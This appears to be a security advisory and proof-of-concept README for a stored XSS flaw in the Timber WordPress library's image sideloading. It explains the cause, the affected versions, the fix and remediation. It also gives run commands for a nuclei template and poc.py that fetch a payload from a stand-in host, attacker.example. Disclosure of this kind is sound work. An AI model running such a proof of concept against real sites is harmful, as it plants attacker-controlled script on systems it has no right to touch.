# GHSA-rp3j-7vhc-xj59 — Timber: `ImageHelper::sideload_image()` stores non-image files (stored XSS)

## What it is

Timber is a PHP library that lets WordPress themes use the Twig template engine. Timber's
image helpers can download ("sideload") an external URL and store it in the WordPress uploads
folder before processing it.

In Timber **2.0.0 – 2.5.2** (and all earlier 2.x releases), `ImageHelper::sideload_image()`
took the file extension from the URL path (`get_sideloaded_file_loc()` keeps whatever extension
`parse_url($url)['path']` has, defaulting to `jpg`) and passed the downloaded bytes to
`wp_upload_bits()`. The `preg_match('/[^\?]+\.(jpe?g|jpe|gif|png)\b/i', $file, $matches)` call in
`sideload_image()` was never checked, and `wp_upload_bits()` only validates the file name
extension against `get_allowed_mime_types()` of the user on whose behalf the request runs — it
does not look at the file contents.

On a default single-site WordPress installation (where `DISALLOW_UNFILTERED_HTML` is not
defined), Editors and Administrators hold `unfiltered_html`, so `get_allowed_mime_types()`
includes `htm|html` and `js`. A theme that passes a user-controlled external URL into a Timber
image helper therefore lets such a user write a remote `.html` (or `.js`) file into
`wp-content/uploads/external/<md5(url)>.<ext>`, where it is served same-origin as `text/html`
and its script runs with the session of anyone who opens the predictable URL.

Even for anonymous visitors and Authors — where `.html`/`.js` are rejected — `sideload_image()`
still stores non-image allowed extensions such as `.txt`, and stores arbitrary bytes (including
HTML markup) under an image extension without checking the content.

Fixed in **2.5.3** (`f8c7b145`, `48246afe`): `sideload_image()` now only accepts an allowlist of
raster image extensions and only stores a downloaded file when `wp_get_image_mime()` detects a
binary image type. Rejected files are not downloaded and `sideload_image()` returns `''`.

## Who is exposed

Timber itself exposes no HTTP route for `sideload_image()`. A site is only exposed when its theme
passes an untrusted external URL to `ImageHelper::sideload_image()`, `Timber\ExternalImage` /
`Timber::get_external_image()`, or one of the Twig image filters (`|resize`, `|retina`,
`|letterbox`, `|tojpg`, `|towebp`). The advisory's example is a theme rendering a post meta value
such as `{{ post.meta('hero_url')|resize(400) }}` where an Author can edit `hero_url`.

## Proof

The supplied template and `poc.py` target a WordPress theme that renders a request-controlled URL
through Timber's Twig filter:

```
<img src="{{ hero_url|resize(400) }}">
```

The PoC:

1. logs in to WordPress as an Editor (`POC_USERNAME`/`POC_PASSWORD`, password defaults to the
   lab value),
2. requests `/?hero_url=<url-encoded payload_url>` so the theme hands the external URL to
   Timber's `resize` filter,
3. fetches `/wp-content/uploads/external/<md5(payload_url)>.html`.

On a vulnerable site the last request returns **HTTP 200**, `Content-Type: text/html`, and the
payload's marker (`TIMBER_SIDELOAD_XSS_PROOF_7f3a9c`). On 2.5.3 the same request returns 404: the
file is never written. That is the proof — the bytes were fetched from a different host and
stored under the web root with an `.html` extension that WordPress would normally not allow for
that user.

Side effect: the vulnerable run leaves a small static `.html` file in
`wp-content/uploads/external/`; remove it after testing. No other state is changed (the Editor
account is only used to log in).

## Running

```
# nuclei template (override the variables for your target)
nuclei -u http://target -t GHSA-rp3j-7vhc-xj59.yaml \
  -var username=editor -var password=<editor password> \
  -var hero_param=hero_url \
  -var payload_url=http://attacker.example/payload.html \
  -var marker=TIMBER_SIDELOAD_XSS_PROOF_7f3a9c

# standalone PoC
python3 -I poc.py <host> <port>
```

Environment variables for `poc.py`: `POC_USERNAME` (default `editor`), `POC_PASSWORD` (default
`$LAB_KEY`), `POC_HERO_PARAM` (default `hero_url`), `POC_PAYLOAD_URL` (default
`http://payload:8080/payload.html`). `payload.html` is a harmless document whose body contains
the marker string and a `document.title` assignment.

`poc.py` exits 0 and prints `ONEDAY-PROOF: ...` when the file is stored and served, 1 when the
target is not vulnerable (404), and 2 on connection errors, unexpected status codes or failed
login.

## Remediation

- Upgrade Timber to 2.5.3 or later.
- Search `wp-content/uploads/external/` (or the folder set by the `timber/sideload_image/subdir`
  filter) for non-image files such as `.html`, `.js` or `.txt` and remove them; upgrading does
  not delete files that were already stored.
- Do not pass user-controlled URLs to Timber's image functions, or validate them against an
  allowlist of image hosts/extensions before rendering.
- Defining `DISALLOW_UNFILTERED_HTML` as `true` on single-site installations removes the `.html`
  and `.js` write for Editors/Administrators, but not the non-image `.txt` write.
